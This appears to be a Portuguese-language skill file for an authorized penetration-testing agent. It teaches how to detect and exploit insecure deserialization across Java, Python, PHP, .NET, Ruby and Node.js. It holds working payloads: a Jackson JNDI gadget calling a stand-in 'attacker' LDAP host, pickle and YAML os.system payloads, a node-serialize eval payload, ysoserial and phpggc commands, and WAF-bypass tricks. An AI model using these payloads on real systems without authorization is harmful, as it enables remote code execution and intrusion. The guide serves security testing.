---
name: insecure-deserialization
description: Blob serializado controlado pelo atacante chegando a unmarshal nativo - gadget chains de RCE, injeção de objeto e forja de token em Java, Python, PHP, .NET, Ruby e Node.js
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Insecure Deserialization

> Uso autorizado apenas. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo, você para.

## Quando usar
Use quando um endpoint recebe um objeto serializado, blob de sessão ou token binário
opaco e entrega isso a uma função nativa de unmarshal da linguagem. Essas funções
reconstroem grafos de objetos inteiros e, por meio de magic methods e gadget chains,
abrem caminho para execução remota de código, bypass de autenticação e manipulação de
lógica. Olhe cookies, token de sessão, campo oculto, parâmetro `data`/`state`/`object`,
fila de mensagem, frame de WebSocket e qualquer coisa em base64 que o servidor depois
"abre". Se o blob entra e um objeto da linguagem sai, essa é a classe.

## Pré-requisitos / escopo
- Engajamento autorizado e com escopo válido (``anubis.guard.scope``); confirme o alvo
  in-scope antes de qualquer teste.
- Sandbox de pé com `git`/`python`/`go` e `interactsh-client` (OAST); adicione JRE ou
  `php-cli` quando precisar dos geradores de Java ou PHP. Proxy de evidência de pé.
- Perfil de ruído/budget definido. Prove o sink com um callback antes de qualquer cadeia
  de execução de comando, e use o comando menos destrutivo possível no PoC. Nada de
  `rm`, nada de reverse shell gratuito: `id` ou um ping OAST provam o ponto.

## Procedimento
Antes de disparar payload nenhum, confirme o formato e a versão: fingerprint errado é
só tempo perdido e ruído no alvo. Blob tem assinatura reconhecível. Java começa com
`ac ed 00 05` (que vira `rO0` em base64). PHP mostra prefixo `O:`/`a:`/`s:`/`b:`/`i:`
depois de decodificar. .NET BinaryFormatter começa com
`00 01 00 00 00 ff ff ff ff`. Python pickle protocolo 2+ começa com `\x80` seguido do
número do protocolo. Ruby Marshal começa com `\x04\x08`. Content-Type binário ou
customizado e indicador de framework (Spring, Struts, Symfony, Rails) ajudam no palpite.
Em white-box, rastreie de trás para frente a partir dos sinks: `pickle.loads`,
`unserialize(`, `ObjectInputStream`/`readObject(`, `BinaryFormatter`, `yaml.load`,
`TypeNameHandling`, `Marshal.load`, `node-serialize.unserialize`.

### Por linguagem

**Java.** Confirme o sink (param HTTP, cookie, RMI, JMX se exposto, T3 do WebLogic,
deserialização em endpoints de gestão), faça fingerprint das versões de biblioteca e gere
o payload para a gadget chain disponível no classpath (Commons Collections, Commons
BeanUtils, Spring, Groovy, Rome, cadeias só de JDK). Em tipagem JSON, quando
`enableDefaultTyping` ou `@JsonTypeInfo` aceita tipo do atacante (Jackson polimórfico):

```json
["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/o", "autoCommit":true}]
```

Esse vetor Jackson leva a JNDI injection, então combine com um servidor LDAP/RMI malicioso
(`marshalsec`) para servir a classe remota.

**Python.** `pickle` executa código por design durante o unpickling, via `__reduce__`:

```python
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
# base64(pickle.dumps(Exploit())) enviado como cookie/param
```

Troque `os.system` por `subprocess.check_output` quando precisar ver a saída de volta no
corpo. Em YAML, `!!python/object/apply:os.system ['id']` quando `yaml.load` é usado no
lugar de `yaml.safe_load`. O `jsonpickle` também instancia objeto arbitrário a partir de
`py/object`.

**PHP.** Injeção de objeto via magic methods (`__wakeup`, `__destruct`, `__toString`,
`__call`, `__get`) montando cadeia POP com classes do framework carregado. Desserialização
de Phar: o wrapper `phar://` dispara unmarshal dos metadados em qualquer operação de
arquivo (`file_exists`, `fopen`, `getimagesize`), então um upload que vira path de Phar já
basta, sem precisar de `unserialize()` explícito.

**.NET.** `BinaryFormatter`/`LosFormatter`/`SoapFormatter` nunca são seguros com entrada
não confiável (RCE total com `ysoserial.net`). `Json.NET` com `TypeNameHandling != None`
aceita `{"$type":"...ObjectDataProvider, PresentationFramework", ...}`. ViewState com MAC
desligado (`enableViewStateMac=false`) ou machine key fraca/vazada permite forjar o
objeto; teste cedo em app `.aspx` e use `ysoserial.net` com o plugin ViewState passando a
machine key.

**Ruby.** `Marshal.load` sobre entrada do usuário leva a gadget chain dependente da versão
de Rails/Devise; o cookie de sessão do Rails assinado com secret fraco também cai
(`rails/secrets` + universal gadget).

**Node.js.** `node-serialize` e `funcster` avaliam função embutida em `{"rce":"_$$ND_FUNC$$_function(){...}()"}`;
IIFE no final do corpo dispara na desserialização.

### Técnicas avançadas

Se o blob é assinado, ataque o esquema: segredo fraco ou confusão de algoritmo no HMAC
permite forjar o payload; teste também caminho de código sem verificação removendo a
assinatura, e length extension em MAC customizado antigo que concatena segredo + dado.
Em desserialização de segunda ordem, armazene o blob em perfil ou importação e dispare
depois (export do admin, aquecimento de cache, job em lote) para atingir um contexto mais
privilegiado. Camada de compressão aninhada (gzip dentro de base64) contorna inspeção
ingênua de WAF; alterne também o content-type ou o local do parâmetro (GET vs POST vs
cookie), use confusão de tipo (array JSON vs objeto atingindo ramos diferentes do
desserializador) e, em PHP legado, smuggling Unicode/UTF-7 e manipulação do contador de
tamanho em string serializada (`s:4:"..."` com tamanho mentido) para quebrar o parser e
injetar propriedade. Em Java, encurte a cadeia com `URLDNS` para só confirmar o sink sem
depender de gadget de execução no classpath.

### Ferramental

A geração de payload é a ferramenta central:

| Ferramenta | Linguagem / formato | Uso |
|------|-------------------|-----|
| **ysoserial** (frohoff) | Java nativo | `CommonsCollections1-7`, `Groovy1`, `Spring1/2` e `URLDNS` para oráculo DNS sem execução. Precisa de JRE. |
| **phpggc** (ambionics) | PHP `unserialize`/Phar | Cadeia POP de Laravel, Symfony, WordPress, Drupal, Monolog. Precisa de `php-cli`. |
| **ysoserial.net** | .NET `BinaryFormatter`/Json.NET/ViewState | Gadgets Windows/.NET. Precisa de .NET/mono, em geral fora de escopo num sandbox Linux. |
| **marshalsec** | Java JNDI/LDAP/RMI | Serve a classe remota para o vetor Jackson/JNDI. Precisa de JRE. |

```
# Java: prove o sink com um oraculo DNS sem execucao ANTES de qualquer cadeia de RCE
java -jar ysoserial.jar URLDNS "http://$(interactsh-client -json | jq -r .host)" | base64 -w0

# PHP: gere uma cadeia POP de Laravel (base64)
./phpggc -b Laravel/RCE9 system id

# PHP: gere um Phar polyglot (parece imagem, dispara na operacao de arquivo)
./phpggc -p phar -o evil.phar -j evil.jpg Monolog/RCE1 system id
```

### Fluxo e validação

Ordem prática: ache os sinks; confirme o formato por magic bytes, mensagem de erro ou
framework; prove o sink com callback OAST (`URLDNS`/interactsh) ou sleep/ping antes de
qualquer PoC de RCE; case a gadget chain com o classpath e a versão identificados; monte o
PoC mínimo com o comando menos destrutivo; e priorize cedo os stores de sessão do servidor
(Java, PHP, Rails), que costumam ter o maior impacto.

Para validar, demonstre que um grafo de objetos controlado alcança o sink perigoso, mostre
o impacto (RCE com comando limitado, objeto de bypass de auth ou manipulação de campo de
privilégio), forneça o payload codificado e o ponto de injeção exato (cookie, parâmetro,
header), e confirme em versão corrigida ou instância alternativa que o payload idêntico
falha de forma segura. Documente biblioteca, versão e nomes de classe da cadeia. Descarte
como falso positivo: blob criptografado ou com HMAC verificado antes do unmarshal; schema
com whitelist de primitivos sem polimorfismo; JSON parseado para dict sem instanciar
objeto; sandbox sem primitiva de rede ou execução (verifique a fundo, não presuma); e erro
que cita classe de serialização mas cujo input nunca chega de fato ao unmarshal.

## Evidência a capturar
- Par request/response HTTP verbatim do proxy com o payload codificado e o ponto de
  injeção exato,
- o callback OAST ou a saída de execução limitada que prova o sink alcançado,
- PoC mínimo com passos de reprodução, mais biblioteca/versão e classes da gadget chain.

## Saída esperada
Findings verificados (``verified``/``reproducible``) com severidade, CVSS, classe OWASP e
evidência vinculada. Prove o impacto com callback ou execução limitada, nunca apenas com
stack trace de erro.
